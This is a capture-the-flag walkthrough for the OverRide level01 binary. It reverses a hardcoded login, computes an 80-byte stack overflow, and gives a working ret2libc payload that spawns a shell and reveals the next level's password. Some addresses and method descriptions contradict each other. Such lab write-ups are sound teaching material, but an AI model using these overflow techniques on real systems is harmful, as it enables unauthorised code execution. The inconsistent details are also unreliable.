# OverRide — Level01  Walkthrough

## What is this level about?

Imagine a lock on a door. The lock looks real, but if you push hard enough on the door frame, the whole frame breaks and the door opens anyway. That's what we're doing here — ignoring the lock entirely and breaking the frame (the stack).

This is a C program that asks for a username and password. The goal is NOT to "guess" the password — but to exploit a bug in the program to gain `level02` privileges.

---

## Methodology To Discovery

### Step 0 — Check the binary's defenses

The very first thing a hacker does is check what protections the binary has. Think of it like checking if a building has cameras, guards, or alarms before you try to get in.

```bash
# This is automatically shown when you SSH in as level01:
RELRO           STACK CANARY      NX            PIE
Partial RELRO   No canary found   NX disabled   No PIE
```

Here's what each one means in simple terms:

| Protection | Status | What it means |
|-----------|--------|---------------|
| Stack Canary | **NONE** | No alarm if we smash the stack — we can overflow freely |
| NX | **DISABLED** | The stack is **executable** — we can run our own code from it |
| PIE | **NONE** | Addresses never change — we know exactly where things are in memory |

**This is a hacker's dream setup.** No canary + executable stack = ret2shellcode attack.

---

### Step 1 — Run it and observe

```bash
./level01
```

```
********* ADMIN LOGIN PROMPT *********
Enter Username: hello
verifying username....
nope, incorrect username...
```

Observations:
- Asks for a username first
- If wrong, exits immediately
- If correct, asks for a password
- There must be a hardcoded username somewhere in the binary

---

### Step 2 — Find all functions (map the territory)

```bash
gdb ./level01 -batch -ex "info functions"
```

```
0x08048464  verify_user_name
0x080484a3  verify_user_pass
0x080484d0  main
```

Three functions that matter. A hacker reads every single one.

---

### Step 3 — Reverse engineer verify_user_name

```bash
gdb ./level01 -batch -ex "disas verify_user_name"
```

Key instructions:
```asm
mov  $0x804a040, %edx   ; our input (stored in a global buffer)
mov  $0x80486a8, %eax   ; a hardcoded string address
mov  $0x7, %ecx         ; compare 7 characters
repz cmpsb              ; compare byte by byte
```

`repz cmpsb` is like doing `strncmp` — it compares 7 bytes of our input against whatever is at address `0x80486a8`. Let's look at that address:

```bash
gdb ./level01 -batch -ex "x/s 0x80486a8"
```

```
0x80486a8: "dat_wil"
```

**Username found: `dat_wil`**

---

### Step 4 — Reverse engineer verify_user_pass

```bash
gdb ./level01 -batch -ex "disas verify_user_pass"
```

```asm
mov  $0x80486b0, %eax   ; another hardcoded string
mov  $0x5, %ecx         ; compare 5 characters
repz cmpsb              ; compare byte by byte
```

```bash
gdb ./level01 -batch -ex "x/s 0x80486b0"
```

```
0x80486b0: "admin"
```

Password found: `admin`. But wait — let's look at how main uses this result...

---

### Step 5 — Discover the broken logic (the trap)

Looking at main's assembly after calling verify_user_pass:

```asm
call   verify_user_pass
mov    %eax, 0x5c(%esp)    ; store result

cmp    $0x0, 0x5c(%esp)
je     <block_A>            ; if result==0, jump to block A
cmp    $0x0, 0x5c(%esp)    ; SAME CHECK AGAIN
je     <block_B>            ; unreachable — already jumped or fell through

; falls here if result != 0
puts("nope, incorrect password...")
return 1

block_A:                    ; result == 0 (correct password)
puts("nope, incorrect password...")  ; STILL WRONG MESSAGE
return 1

block_B:                    ; DEAD CODE — never reached
return 0
```

**The password check is intentionally broken.** Whether you enter `admin` or garbage, you always get "nope, incorrect password". There is NO legitimate way to pass this check.

The game is telling you: **stop trying to log in correctly. Break the stack instead.**

---

### Step 6 — Find the vulnerability

In main, the password input works like this:

```asm
lea    0x1c(%esp), %eax    ; password buffer starts at esp+0x1c
movl   $0x64, 0x4(%esp)    ; reads UP TO 100 bytes (0x64 = 100)
call   fgets
```

But from our GDB analysis:
- Buffer address: `0xffffd6ac`
- Saved return address (EIP) location: `0xffffd6fc`
- Distance: `0xffffd6fc - 0xffffd6ac = 80 bytes`

**fgets reads 100 bytes into a buffer that only has 80 bytes before the return address.**

That means bytes 81-84 overwrite EIP — the address the CPU jumps to when the function ends.

### What is EIP / the return address?

When `main` finishes, the CPU needs to know where to go back to. That address is saved on the stack. If we overwrite it with OUR address, the CPU jumps to OUR code instead.

```
Stack layout (low to high addresses):
┌─────────────────────────────┐ ← 0xffffd6ac  (buffer starts here)
│  our input goes here        │
│  (shellcode + padding)      │
│  ...80 bytes total...       │
├─────────────────────────────┤ ← 0xffffd6f0  (saved ebx)
│  saved registers            │
├─────────────────────────────┤ ← 0xffffd6f8  (saved ebp)
│  saved base pointer         │
├─────────────────────────────┤ ← 0xffffd6fc  (saved EIP) ← WE OVERWRITE THIS
│  return address             │
└─────────────────────────────┘
```

---

## How I Deduced This Path

### Why did I choose this route?

1. **Checked defenses first:** When I saw `No canary` and `NX disabled`, I immediately knew this was a classic buffer overflow level.

2. **Ran the program:** I saw it asks for username then password. This is a common CTF pattern.

3. **Reverse engineered:** I found `verify_user_name` and `verify_user_pass`. When I saw `repz cmpsb`, I knew it was comparing against hardcoded strings.

4. **Discovered broken logic:** When I saw that even the correct password still gives "nope", I knew there was no "legitimate" solution. I must exploit the vulnerability.

5. **Analyzed fgets:** `fgets(buf, 100, stdin)` with `buf[64]` = obvious buffer overflow.

6. **Calculated the distance:** Used GDB to find the distance between buffer start and EIP = 80 bytes.

---

## Method 1: ret2libc (Using Existing Functions)

### The Idea:
Instead of writing our own code, we use the existing `system()` function from the C library (`libc`). We pass `"/bin/sh"` as its argument.

### Addresses we need:
```bash
(gdb) p system
$1 = {<text variable, no debug info>} 0xf7e6aed0 <system>

(gdb) find 0xf7e2c000, +9999999, "/bin/sh"
0xf7f897ec
1 pattern found.

(gdb) x/s 0xf7f897ec
0xf7f897ec:      "/bin/sh"
```

### Payload Structure:

```
[dat_wil\n] + ["a" × 80] + [system() addr] + [fake ret] + [/bin/sh addr]
     8 bytes       80 bytes          4 bytes          4 bytes         4 bytes
```

### Why 80 "a"s?
- Buffer starts at `0xffffd6cc`
- EIP is at `0xffffd71c`
- Difference: `0x50` = 80 bytes
- We fill 80 bytes to reach EIP
- The following bytes (4) overwrite EIP

### The Exploit:

```bash
(python -c 'print("dat_wil\n"+"a"*80+"\xd0\xae\xe6\xf7bbbb\xec\x97\xf8\xf7")'; cat) | ./level01
```

### Byte Explanation:
| Part | Bytes | Meaning |
|------|-------|---------|
| `\xd0\xae\xe6\xf7` | `0xf7e6aed0` | Address of `system()` (little-endian) |
| `bbbb` | any 4 bytes | Fake return address for `system()` |
| `\xec\x97\xf8\xf7` | `0xf7f897ec` | Address of `"/bin/sh"` in libc |

### Why `cat` at the end?
Without `cat`, the pipe closes after Python finishes printing, and the shell we spawn has no stdin to read from — it dies instantly. The `cat` keeps stdin open so we can type commands into our spawned shell.

---

## Full Concept Map

```
Binary has no canary → we can overflow without triggering alarms
      +
NX disabled → stack memory is executable
      +
fgets reads 100 bytes into 80-byte-to-EIP buffer → we control EIP
      +
Shellcode placed in buffer, EIP pointed at buffer
      =
Shell as level02
```

---

## Key Concepts Explained Simply

### Stack Buffer Overflow
Imagine a glass that holds 80ml. You pour 100ml in. The extra 20ml spills onto the table and ruins your notebook. In our case, the "notebook" is the return address — and we control what spills onto it.

### ret2shellcode
Since the stack is executable (NX disabled), we can write actual CPU instructions into the buffer. Then we redirect EIP to those instructions. The CPU happily runs our code.

### ret2libc
Instead of writing our own code, we use existing functions in the C library. We call `system("/bin/sh")` directly.

### repz cmpsb
A CPU instruction that compares strings one byte at a time. `repz` means "repeat while equal", `cmpsb` means "compare string bytes". It's the assembly version of `strncmp`.

### Little-Endian
x86 processors store multi-byte values in reverse order. `0xffffd6ac` becomes the bytes `\xac\xd6\xff\xff`. Least significant byte first.

### struct.pack('<I', address)
Converts a Python integer into 4 raw bytes in little-endian format.

### Why `cat` keeps the shell alive
When you pipe into a program, stdin is the pipe. Once the pipe closes (Python finishes), the program's stdin hits EOF. A shell reading EOF exits immediately. `cat` with no arguments reads from YOUR terminal and keeps the pipe open, so you can type commands into the shell.

---

## Checklist

- [ ] Check defenses (checksec)
- [ ] Run the program and observe behavior
- [ ] List functions (info functions)
- [ ] Reverse engineer every function
- [ ] Search for hardcoded strings (x/s)
- [ ] Analyze main's logic after checks
- [ ] Find the vulnerability (fgets with size > buffer)
- [ ] Calculate distance to EIP using GDB
- [ ] Build the payload
- [ ] Test the exploit
- [ ] Get the flag!

---

## Get the Flag

When the correct exploit hits:

```bash
whoami
# level02

cat /home/users/level02/.pass
# PwBLgNa8p8MTKW57S7zxVAQCxnCpV8JqTTs9XEBv
```

Then:
```bash
su level02
# paste the password
```

---

## Source

Level from the OverRide series (CTF)
